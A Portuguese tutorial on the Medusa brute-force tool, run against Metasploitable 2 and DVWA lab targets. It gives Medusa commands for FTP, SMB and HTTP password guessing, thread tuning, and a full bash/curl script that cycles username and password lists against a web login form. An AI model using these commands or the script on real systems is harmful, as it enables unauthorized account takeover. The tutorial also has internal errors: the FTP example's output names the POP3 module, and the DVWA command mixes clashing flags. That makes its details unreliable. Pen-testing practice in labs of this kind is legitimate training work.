# Guia Prático: Medusa para Ataques de Força Bruta

## O que é Medusa?

**Medusa** é uma ferramenta de auditoria de segurança paralela e modular, projetada para testar a força de senhas em diversos protocolos de rede. Diferentemente de outras ferramentas, Medusa é otimizada para velocidade e suporta múltiplos protocolos simultaneamente.

### Características Principais

- **Paralelização**: Testa múltiplas credenciais simultaneamente
- **Múltiplos Protocolos**: Suporta FTP, HTTP, SSH, SMB, MySQL, PostgreSQL, Telnet e muitos outros
- **Flexibilidade**: Permite usar wordlists personalizadas ou gerar senhas dinamicamente
- **Eficiência**: Reduz significativamente o tempo de teste em comparação com ferramentas sequenciais

## Instalação do Medusa

### No Kali Linux

O Medusa geralmente já está pré-instalado no Kali Linux. Para verificar:

```bash
medusa -h
```

Se não estiver instalado, instale com:

```bash
sudo apt-get update
sudo apt-get install medusa
```

## Sintaxe Básica

```bash
medusa -h <host> -u <usuário> -P <arquivo_senhas> -M <módulo> [opções]
```

### Parâmetros Principais

| Parâmetro | Descrição |
|-----------|-----------|
| `-h` | Endereço IP ou hostname do alvo |
| `-u` | Nome de usuário único para testar |
| `-U` | Arquivo contendo lista de usuários |
| `-p` | Senha única para testar |
| `-P` | Arquivo contendo lista de senhas |
| `-M` | Módulo a ser usado (ftp, http, ssh, smb, etc.) |
| `-t` | Número de threads paralelos (padrão: 6) |
| `-T` | Tempo limite de conexão em segundos |
| `-f` | Parar após encontrar uma credencial válida |
| `-v` | Modo verbose (exibir mais detalhes) |
| `-n` | Porta não padrão |
| `-m` | Opções específicas do módulo |

## Exemplos Práticos

### 1. Ataque de Força Bruta em FTP

```bash
medusa -h 192.168.56.102 -U wordlists/usernames.txt -P wordlists/passwords.txt -M ftp -f
```

**Explicação**:
- `-h 192.168.56.102`: Alvo é o Metasploitable 2
- `-U wordlists/usernames.txt`: Usa lista de usuários
- `-P wordlists/passwords.txt`: Usa lista de senhas
- `-M ftp`: Módulo FTP
- `-f`: Para após encontrar a primeira credencial válida

**Saída Esperada**:
```
Medusa v2.2 (c) JoMo-Kun / Foofus Networks <jmk@foofus.net>

[*] Using the Medusa/POP3 (TCP/110) module (default port).
[*] Host: 192.168.56.102
[*] User: msfadmin (1 of 46)
[*] Password: msfadmin (1 of 37)
[+] [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin
[*] Medusa: Scan Complete (0:00:15.123456 elapsed)
```

### 2. Ataque em Formulário Web (DVWA)

O DVWA requer um módulo HTTP com parâmetros específicos:

```bash
medusa -h 192.168.56.102 -U wordlists/usernames.txt -P wordlists/passwords.txt -M http -m "GET" -u "admin" -d /dvwa/ -f
```

**Alternativa com curl (mais flexível)**:

```bash
#!/bin/bash
# Script para força bruta no DVWA
TARGET="http://192.168.56.102/dvwa/login.php"
USERS_FILE="wordlists/usernames.txt"
PASS_FILE="wordlists/passwords.txt"

while IFS= read -r user; do
    while IFS= read -r pass; do
        echo "[*] Testando: $user:$pass"
        RESPONSE=$(curl -s -c cookies.txt -b cookies.txt \
            -d "username=$user&password=$pass&Login=Login" \
            "$TARGET")
        
        if echo "$RESPONSE" | grep -q "Welcome"; then
            echo "[+] Credencial encontrada: $user:$pass"
            break 2
        fi
    done < "$PASS_FILE"
done < "$USERS_FILE"
```

### 3. Ataque em SMB (Samba)

```bash
medusa -h 192.168.56.102 -U wordlists/usernames.txt -P wordlists/passwords.txt -M smbnt -f
```

**Opções Adicionais para SMB**:
- `-m PASS` ou `-m HASH`: Especificar tipo de autenticação
- `-n 445`: Usar porta 445 (SMB)

## Otimizações e Dicas

### 1. Aumentar Velocidade com Threads

```bash
medusa -h 192.168.56.102 -U wordlists/usernames.txt -P wordlists/passwords.txt -M ftp -t 16
```

**Nota**: Aumentar threads pode causar detecção por IDS/IPS. Use com cuidado em ambientes reais.

### 2. Usar Senhas Específicas por Usuário

Crie um arquivo no formato `username:password`:

```bash
medusa -h 192.168.56.102 -C credenciais.txt -M ftp -f
```

### 3. Salvar Resultados em Arquivo

```bash
medusa -h 192.168.56.102 -U wordlists/usernames.txt -P wordlists/passwords.txt -M ftp -f -o resultados.txt
```

### 4. Modo Verbose para Debugging

```bash
medusa -h 192.168.56.102 -u admin -P wordlists/passwords.txt -M ftp -v
```

## Módulos Disponíveis

| Módulo | Protocolo | Porta Padrão |
|--------|-----------|--------------|
| ftp | FTP | 21 |
| ssh | SSH | 22 |
| telnet | Telnet | 23 |
| smtp | SMTP | 25 |
| http | HTTP (GET/POST) | 80 |
| https | HTTPS (GET/POST) | 443 |
| smbnt | SMB/CIFS | 445 |
| mysql | MySQL | 3306 |
| postgres | PostgreSQL | 5432 |
| vnc | VNC | 5900 |

## Considerações Éticas e Legais

⚠️ **Aviso Importante**:

- Medusa deve ser usado **apenas em ambientes de teste autorizados**
- Usar Medusa contra sistemas sem permissão é **ilegal**
- Em ambientes corporativos, obtenha **autorização escrita** antes de qualquer teste
- Registre todas as atividades para fins de auditoria

## Conclusão

Medusa é uma ferramenta poderosa para auditoria de segurança. Dominar seu uso é essencial para profissionais de segurança da informação. Pratique em ambientes controlados e sempre respeite as leis e regulamentações locais.
